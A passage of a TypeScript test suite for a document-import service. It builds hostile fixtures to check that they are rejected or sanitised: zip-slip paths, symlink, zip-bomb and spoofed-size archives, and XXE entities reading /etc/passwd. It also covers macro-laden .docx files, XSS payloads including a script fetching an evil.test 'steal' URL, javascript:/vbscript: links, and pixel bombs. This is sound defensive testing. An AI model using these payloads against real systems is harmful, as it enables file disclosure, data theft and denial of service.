  const ok = validateZipEntryPath('folder/sub/Page.md');
  assert.equal(ok.normalized, 'folder/sub/Page.md');
  assert.equal(ok.isDir, false);
});

test('ZIP scanner rejects symlinks, encrypted entries, NFC/case-fold duplicates, and spoofed sizes', async () => {
  await withTempDir(async (dir) => {
    // 5a. Symlink entry (Unix mode S_IFLNK = 0o120000 in upper 16 bits of externalFileAttributes)
    const symlinkZip = buildRawZip([
      {
        name: 'link.md',
        data: Buffer.from('/etc/passwd'),
        versionMadeBy: (3 << 8) | 20,
        externalFileAttributes: (0o120777 << 16) >>> 0,
      },
    ]);
    const symlinkPath = join(dir, 'symlink.zip');
    await writeFile(symlinkPath, symlinkZip);
    await assert.rejects(
      () => scanZipArchive(symlinkPath, NOTION_ZIP_BUDGET),
      (err: unknown) => err instanceof ZipSecurityError && err.code === 'UNSAFE_ARCHIVE',
    );

    // 5b. Encrypted entry (general purpose bit 0 = 1)
    const encZip = buildRawZip([
      { name: 'secret.md', data: Buffer.from('hello'), compress: true, generalPurposeBitFlag: 0x0001 },
    ]);
    const encPath = join(dir, 'encrypted.zip');
    await writeFile(encPath, encZip);
    await assert.rejects(
      () => scanZipArchive(encPath, NOTION_ZIP_BUDGET),
      (err: unknown) => err instanceof Error && 'code' in err && (err as { code?: string }).code === 'ENCRYPTED_ARCHIVE',
    );

    // 5c. Duplicate entries colliding under NFC + case-folding (`Café.md` vs `cafe\u0301.md`)
    const dupZip = buildRawZip([
      { name: 'Caf\u00e9.md', data: Buffer.from('# One'), generalPurposeBitFlag: 0x0800 },
      { name: 'cafe\u0301.md', data: Buffer.from('# Two'), generalPurposeBitFlag: 0x0800 },
    ]);
    const dupPath = join(dir, 'dup.zip');
    await writeFile(dupPath, dupZip);
    await assert.rejects(
      () => scanZipArchive(dupPath, NOTION_ZIP_BUDGET),
      (err: unknown) => err instanceof ZipSecurityError && err.code === 'DUPLICATE_ARCHIVE_ENTRY',
    );

    // 5d. Zip-slip entry inside actual ZIP binary
    const slipZip = buildRawZip([
      { name: '../outside.md', data: Buffer.from('# Escape') },
    ]);
    const slipPath = join(dir, 'slip.zip');
    await writeFile(slipPath, slipZip);
    await assert.rejects(
      () => scanZipArchive(slipPath, NOTION_ZIP_BUDGET),
      (err: unknown) => err instanceof ZipSecurityError && (err.code === 'PATH_TRAVERSAL' || err.code === 'INVALID_ARCHIVE'),
    );

    // 5e. Spoofed uncompressed size in header (claims 5 bytes, actually inflates to 500 bytes)
    const spoofZip = buildRawZip([
      { name: 'spoof.md', data: Buffer.alloc(500, 0x41), compress: true, spoofUncompressedSize: 5 },
    ]);
    const spoofPath = join(dir, 'spoof.zip');
    await writeFile(spoofPath, spoofZip);
    await assert.rejects(
      () => scanZipArchive(spoofPath, NOTION_ZIP_BUDGET),
      (err: unknown) => err instanceof ZipSecurityError,
    );
  });
});

test('ZIP bomb guards reject high ratio, compound nested ratio, entry count cap, and uncompressed budget', async () => {
  await withTempDir(async (dir) => {
    // 6a. High compression ratio (> 100:1) — 2 MB of zeros compresses to ~2 KB (~1000:1)
    const bombZip = buildRawZip([
      { name: 'zeros.md', data: Buffer.alloc(2 * 1024 * 1024, 0x41), compress: true },
    ]);
    const bombPath = join(dir, 'ratio-bomb.zip');
    await writeFile(bombPath, bombZip);
    await assert.rejects(
      () => scanZipArchive(bombPath, NOTION_ZIP_BUDGET),
      (err: unknown) => err instanceof ZipSecurityError && err.code === 'ZIP_BOMB_DETECTED',
    );

    // 6b. Compound nested zip bomb (outer zip compresses inner zip of repetitive text)
    const inner = zipSync({ 'page.md': Buffer.alloc(1_500_000, 0x61) }, { level: 9 });
    const outer = zipSync({ 'Export-11111111-1111-4111-8111-111111111111.zip': inner }, { level: 9 });
    const nestedPath = join(dir, 'nested-bomb.zip');
    await writeFile(nestedPath, outer);
    await assert.rejects(
      () =>
        executeImportWorkerTask({
          inputPath: nestedPath,
          filename: 'nested-bomb.zip',
          formatHint: 'notion_zip',
          tempDir: dir,
          compressedBytes: outer.length,
        }),
      (err: unknown) => err instanceof ZipSecurityError && err.code === 'ZIP_BOMB_DETECTED',
    );

    // 6c. Entry count cap (> maxEntries)
    const entries = Array.from({ length: 12 }, (_, i) => ({
      name: `p${i}.md`,
      data: Buffer.from(`# Page ${i}`),
    }));
    const manyZip = buildRawZip(entries);
    const manyPath = join(dir, 'many.zip');
    await writeFile(manyPath, manyZip);
    await assert.rejects(
      () => scanZipArchive(manyPath, { ...NOTION_ZIP_BUDGET, maxEntries: 5 }),
      (err: unknown) => err instanceof ZipSecurityError && err.code === 'TOO_MANY_ENTRIES',
    );

    // 6d. Uncompressed total budget cap
    const overBudgetPath = join(dir, 'over-budget.zip');
    await writeFile(overBudgetPath, manyZip);
    await assert.rejects(
      () => scanZipArchive(overBudgetPath, { ...NOTION_ZIP_BUDGET, maxTotalUncompressedBytes: 20 }),
      (err: unknown) => err instanceof ZipSecurityError && err.code === 'ARCHIVE_TOO_LARGE',
    );
  });
});

// ── 6. Malicious .docx fixtures (XXE/DTD, chunk boundary, UTF-16, OLE, macro)

test('.docx security rejects XXE/DTD (including chunk boundary & UTF-16), OLE encrypted, strips macros, blocks external r:link', async () => {
  await withTempDir(async (dir) => {
    // 7a. XXE / DOCTYPE in word/document.xml
    const xxeDocx = zipSync({
      '[Content_Types].xml': strToU8('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>'),
      'word/document.xml': strToU8(
        `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><w:document>&xxe;</w:document>`,
      ),
    });
    const xxePath = join(dir, 'xxe.docx');
    await writeFile(xxePath, xxeDocx);
    await assert.rejects(
      () => validateAndRepackageDocx(xxePath, xxeDocx.length, DOCX_ZIP_BUDGET),
      (err: unknown) => err instanceof ZipSecurityError && err.code === 'UNSAFE_XML',
    );

    // 7b. DOCTYPE placed right across a 64 KiB stream boundary
    const padding = ' '.repeat(65_530);
    const splitDtdDocx = zipSync({
      '[Content_Types].xml': strToU8('<Types/>'),
      'word/document.xml': strToU8(`<?xml version="1.0"?>${padding}<!DOCTYPE evil><w:document/>`),
    });
    const splitPath = join(dir, 'split-dtd.docx');
    await writeFile(splitPath, splitDtdDocx);
    await assert.rejects(
      () => validateAndRepackageDocx(splitPath, splitDtdDocx.length, DOCX_ZIP_BUDGET),
      (err: unknown) => err instanceof ZipSecurityError && err.code === 'UNSAFE_XML',
    );

    // 7c. UTF-16LE XML (NUL bytes / BOM) smuggling DOCTYPE
    const utf16Xml = Buffer.concat([
      Buffer.from([0xff, 0xfe]),
      Buffer.from('<?xml version="1.0"?><!DOCTYPE foo><w:document/>', 'utf16le'),
    ]);
    const utf16Docx = zipSync({
      '[Content_Types].xml': strToU8('<Types/>'),
      'word/document.xml': utf16Xml,
    });
    const utf16Path = join(dir, 'utf16.docx');
    await writeFile(utf16Path, utf16Docx);
    await assert.rejects(
      () => validateAndRepackageDocx(utf16Path, utf16Docx.length, DOCX_ZIP_BUDGET),
      (err: unknown) => err instanceof ZipSecurityError && err.code === 'UNSAFE_XML',
    );

    // 7d. Password-protected OLE compound binary .docx (D0 CF 11 E0 A1 B1 1A E1)
    const olePath = join(dir, 'encrypted.docx');
    await writeFile(olePath, Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1, 0, 0, 0, 0]));
    await assert.rejects(
      () =>
        executeImportWorkerTask({
          inputPath: olePath,
          filename: 'encrypted.docx',
          formatHint: 'docx',
          tempDir: dir,
          compressedBytes: 12,
        }),
      (err: unknown) => err instanceof Error && 'code' in err && (err as { code?: string }).code === 'ENCRYPTED_ARCHIVE',
    );

    // 7e. Macro part (`word/vbaProject.bin`) is stripped during canonical repackaging
    const macroDocx = zipSync({
      '[Content_Types].xml': strToU8('<Types/>'),
      'word/document.xml': strToU8('<w:document><w:body/></w:document>'),
      'word/vbaProject.bin': strToU8('macro-payload'),
    });
    const macroPath = join(dir, 'macro.docx');
    await writeFile(macroPath, macroDocx);
    const { canonicalBuffer } = await validateAndRepackageDocx(macroPath, macroDocx.length, DOCX_ZIP_BUDGET);
    const canonicalEntries = Object.keys(unzipSync(canonicalBuffer));
    assert.ok(!canonicalEntries.includes('word/vbaProject.bin'), 'macro binary stripped from canonical docx');

    // 7f. External image relationship (`TargetMode="External"`) — mammoth must NOT read local/remote files
    const extRelDocx = zipSync({
      '[Content_Types].xml': strToU8(
        `<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>`,
      ),
      '_rels/.rels': strToU8(
        `<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>`,
      ),
      'word/_rels/document.xml.rels': strToU8(
        `<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rIdImg" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="file:///etc/passwd" TargetMode="External"/>
</Relationships>`,
      ),
      'word/document.xml': strToU8(
        `<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:pic="http://schemas.openxmlformats.org/drawingml/2006/picture">
  <w:body>
    <w:p><w:r><w:t>Safe paragraph</w:t></w:r></w:p>
    <w:p><w:r><w:drawing><wp:inline><a:graphic><a:graphicData><pic:pic><pic:blipFill><a:blip r:link="rIdImg"/></pic:blipFill></pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r></w:p>
  </w:body>
</w:document>`,
      ),
    });
    const extRelPath = join(dir, 'ext-rel.docx');
    await writeFile(extRelPath, extRelDocx);
    const plan = await executeImportWorkerTask({
      inputPath: extRelPath,
      filename: 'ext-rel.docx',
      formatHint: 'docx',
      tempDir: dir,
      compressedBytes: extRelDocx.length,
    });
    assert.equal(plan.images.length, 0, 'external r:link must never be read or embedded');
    assert.match(jsonToText(await readDocJson(plan.documents[0]!.jsonPath)), /Safe paragraph/);
  });
});

// ── 7. Script-laden HTML, hostile URLs, forged nodes, depth/colspan/HTML-block DoS

test('HTML and Markdown import strip XSS payloads, dangerous URLs, remote images, and cap HTML blocks', async () => {
  await withTempDir(async (dir) => {
    const hostileHtml = `<!doctype html><html><body>
      <script>fetch("https://evil.test/steal")</script>
      <iframe src="https://evil.test/frame"></iframe>
      <svg onload="alert(1)"><circle r="10"/></svg>
      <math><mtext>mathml</mtext></math>
      <template><img src=x onerror=alert(1)></template>
      <p onclick="alert(2)">
        <a href="java\tscript:alert(3)">bad js link</a>
        <a href="vbscript:msgbox(1)">bad vbs</a>
        <a href="data:text/html,<script>alert(4)</script>">bad data</a>
        <a href="https://safe.example/path">good link</a>
      </p>
      <img src="https://evil.test/tracker.png" alt="tracker" />
      <table><tr><td colspan="99999" rowspan="5000">wide cell</td></tr></table>
    </body></html>`;
    const htmlPath = join(dir, 'hostile.html');
    await writeFile(htmlPath, hostileHtml, 'utf8');

    const plan = await executeImportWorkerTask({
      inputPath: htmlPath,
      filename: 'hostile.html',
      formatHint: 'html',
      tempDir: dir,
      compressedBytes: Buffer.byteLength(hostileHtml, 'utf8'),
    });

    const doc = await readDocJson(plan.documents[0]!.jsonPath);
    const serialized = JSON.stringify(doc);
    assert.doesNotMatch(serialized, /javascript:/i);
    assert.doesNotMatch(serialized, /vbscript:/i);
    assert.doesNotMatch(serialized, /data:text\/html/i);
    assert.doesNotMatch(serialized, /evil\.test\/steal/i);
    assert.doesNotMatch(serialized, /evil\.test\/frame/i);
    assert.doesNotMatch(serialized, /onclick/i);
    assert.doesNotMatch(serialized, /onerror/i);
    assert.match(serialized, /https:\/\/safe\.example\/path/);
    assert.equal(collectNodes(doc, (n) => n.type === 'image').length, 0, 'remote image stripped (no auto-loading <img>)');
    assert.ok(plan.report.droppedRemoteImages >= 1, 'remote image drop counted in report');

    const cells = collectNodes(doc, (n) => n.type === 'tableCell');
    assert.equal(cells.length, 1);
    assert.ok((Number(cells[0]!.attrs?.colspan) || 1) <= SANITIZE_LIMITS.maxTableSpan, 'colspan clamped');
    assert.ok((Number(cells[0]!.attrs?.rowspan) || 1) <= SANITIZE_LIMITS.maxTableSpan, 'rowspan clamped');

    // Markdown with 600 HTML blocks must stay fast and cap HTML parsing cleanly
    const manyHtmlBlocks = Array.from({ length: 600 }, (_, i) => `<div>block ${i}</div>\n`).join('\n');
    const mdPath = join(dir, 'many-html.md');
    await writeFile(mdPath, manyHtmlBlocks, 'utf8');
    const started = Date.now();
    const mdPlan = await executeImportWorkerTask({
      inputPath: mdPath,
      filename: 'many-html.md',
      formatHint: 'markdown',
      tempDir: dir,
      compressedBytes: Buffer.byteLength(manyHtmlBlocks, 'utf8'),
    });
    assert.ok(Date.now() - started < 5_000, '600 HTML blocks processed rapidly in single shared Window');
    assert.equal(mdPlan.documents.length, 1);
  });
});

test('JSON structural sanitizer removes forged taskView/nativeMention, enforces depth cap, and whitelists attrs', () => {
  // Build 50-deep nested blockquote
  let nested: JSONContent = { type: 'paragraph', content: [{ type: 'text', text: 'deep' }] };
  for (let i = 0; i < 50; i++) nested = { type: 'blockquote', content: [nested] };

  const dirty: JSONContent = {
    type: 'doc',
    content: [
      { type: 'taskView', attrs: { id: 'forged-tv', projectId: 'secret-proj' } },
      {
        type: 'paragraph',
        attrs: { id: 'forged-block-id', onclick: 'evil()' } as Record<string, unknown>,
        content: [
          { type: 'nativeMention', attrs: { kind: 'user', id: 'u-1', label: 'Secret User' } },
          {
            type: 'text',
            text: 'click',
            marks: [{ type: 'link', attrs: { href: 'https://good.test', target: '_top', onclick: 'bad()' } }],
          },
        ],
      },
      nested,
    ],
  };

  const result = sanitizeImportedJson(dirty);
  assert.equal(collectNodes(result.json, (n) => n.type === 'taskView').length, 0, 'forged taskView dropped');
  assert.equal(collectNodes(result.json, (n) => n.type === 'nativeMention').length, 0, 'forged nativeMention dropped');
  const firstPara = result.json.content?.[0];
  assert.notEqual(firstPara?.attrs?.id, 'forged-block-id', 'forged block id stripped');
  assert.equal(firstPara?.attrs?.onclick, undefined, 'unknown attr stripped');
  const linkNode = collectNodes(result.json, (n) => n.type === 'text' && Array.isArray(n.marks) && n.marks.some((m) => m.type === 'link'))[0];
  assert.equal(linkNode?.marks?.[0]?.attrs?.href, 'https://good.test/', 'safe link href preserved');
  assert.equal(linkNode?.marks?.[0]?.attrs?.target, '_blank', 'hostile target=_top replaced by safe schema default');
  assert.equal(linkNode?.marks?.[0]?.attrs?.onclick, undefined, 'onclick stripped from link attrs');
  assert.ok(result.droppedUnsafeCount >= 2, 'dropped forged nodes counted');

  // Direct link sanitizer edge cases
  assert.equal(sanitizeLinkHref('javascript:alert(1)').href, null);
  assert.equal(sanitizeLinkHref('javascript:alert(1)').unsafe, true);
  assert.equal(sanitizeLinkHref('  JaVa\nScRiPt:alert(1)').href, null);
  assert.equal(sanitizeLinkHref('//evil.test/phish').href, null);
  assert.equal(sanitizeLinkHref('/d/12345678-1234-4123-8123-123456789abc').href, '/d/12345678-1234-4123-8123-123456789abc');
  assert.equal(sanitizeLinkHref('mailto:user@example.com').href, 'mailto:user@example.com');
  assert.equal(sanitizeImportVersionName('../dir/my\u0000doc.md'), 'Imported from my doc.md');
});

// ── 8. Raster pixel bomb, XML sanitizer, Content-Disposition, admission, splitting

test('raster image validator rejects pixel bombs (>16384px or >50MP) and accepts valid PNG/JPEG', () => {
  const validPng = makePng(32, 24);
  const inspected = inspectRasterImage('chart.png', validPng);
  assert.ok(inspected);
  assert.equal(inspected.mimeType, 'image/png');
  assert.equal(inspected.width, 32);
  assert.equal(inspected.height, 24);

  const hugeDimPng = makePng(50_000, 10, false);
  assert.equal(parseRasterDimensions('image/png', hugeDimPng), null, 'dimension > 16384 rejected');
  assert.equal(inspectRasterImage('bomb.png', hugeDimPng), null);

  const hugeAreaPng = makePng(10_000, 6_000, false); // 60 MP > 50 MP
  assert.equal(parseRasterDimensions('image/png', hugeAreaPng), null, 'area > 50 MP rejected');

  // XML 1.0 control-char stripping & Content-Disposition RFC 5987
  assert.equal(sanitizeXmlText('ok\u0000\u0008\u000b\u000c\u001f\t\n\r!'), 'ok\t\n\r!');
  const cd = contentDispositionAttachment('Q4 "Plan" / Café', 'docx');
  assert.match(cd, /^attachment; filename="[^"]+"; filename\*=UTF-8''/);
  assert.doesNotMatch(cd, /[\r\n]/);

  // Surrogate-pair boundary at 119 ASCII chars + emoji (2 UTF-16 code units) & lone surrogates must never throw URIError
  const emojiBoundary = `${'a'.repeat(119)}\u{1F680}`;
  const cdEmoji = contentDispositionAttachment(emojiBoundary, '.docx');
  assert.match(cdEmoji, /filename\*=UTF-8''a{119}\.docx$/);
  const cdLone = contentDispositionAttachment(`Bad \uD800 Title`, '.md');
  assert.match(cdLone, /filename\*=UTF-8''Bad%20Title\.md$/);
});

test('shared impex-admission gate enforces weighted processing slots and per-user upload slots', () => {
  _resetImpexAdmissionForTest();
  const r1 = acquireImpexProcessingSlot(1);
  const r2 = acquireImpexProcessingSlot(1);
  assert.equal(_getImpexAdmissionStatsForTest().activeProcessingWeight, 2);
  assert.throws(() => acquireImpexProcessingSlot(1), (err: unknown) => err instanceof ImpexBusyError && err.status === 503);
  r1();
  assert.throws(() => acquireImpexProcessingSlot(2), ImpexBusyError, 'weight-2 import cannot overlap with weight-1 export');
  r2();
  const heavy = acquireImpexProcessingSlot(2);
  assert.throws(() => acquireImpexProcessingSlot(1), ImpexBusyError, 'weight-1 export blocked while weight-2 import runs');
  heavy();

  const u1 = acquireImpexUploadSlot('user-a');
  assert.throws(() => acquireImpexUploadSlot('user-a'), ImpexBusyError, '1 concurrent upload per user');
  const u2 = acquireImpexUploadSlot('user-b');
  assert.throws(() => acquireImpexUploadSlot('user-c'), ImpexBusyError, 'max 2 global concurrent uploads');
  u1();
  u2();
  assert.equal(_getImpexAdmissionStatsForTest().activeUploads, 0);
});

test('splitDocumentToFit splits an oversized document into parts each within the Yjs byte cap', () => {
  // Minimum clamp inside splitDocumentToFit is 64 KiB, so build ~100 KiB of text across 60 blocks.
  const blocks: JSONContent[] = Array.from({ length: 60 }, (_, i) => ({
    type: 'paragraph',
    content: [{ type: 'text', text: `Section ${i}: ${'Lorem ipsum dolor sit amet consectetur adipiscing elit '.repeat(35)}` }],
  }));
  const bigDoc: JSONContent = { type: 'doc', content: blocks };
  const cap = 64 * 1024;
  assert.ok(measureEncodedYjsBytes(bigDoc) > cap, 'source doc exceeds 64 KiB test cap');

  const parts = splitDocumentToFit(bigDoc, 'Big Handbook', cap);
  assert.ok(parts.length >= 2, `expected >= 2 parts, got ${parts.length}`);
  assert.equal(parts[0]!.title, 'Big Handbook');
  assert.equal(parts[1]!.title, 'Big Handbook (Part 2)');
  for (const part of parts) {
    assert.ok(part.sizeBytes <= cap, `part "${part.title}" encoded bytes (${part.sizeBytes}) <= ${cap}`);
  }
  const combinedText = parts.map((p) => jsonToText(p.json)).join('\n');
  assert.match(combinedText, /Section 0:/);
  assert.match(combinedText, /Section 59:/);
});

test('worker runner rejects unknown/empty uploads cleanly with ImportWorkerError', async () => {
  await withTempDir(async (dir) => {
    const badPath = join(dir, 'script.exe');
    await writeFile(badPath, 'not a document', 'utf8');
    await assert.rejects(
      () =>
        runImportWorker({
          inputPath: badPath,
          filename: 'script.exe',
          tempDir: dir,
          compressedBytes: 14,
        }),
      (err: unknown) => err instanceof ImportWorkerError && err.status === 400,
    );
  });
});
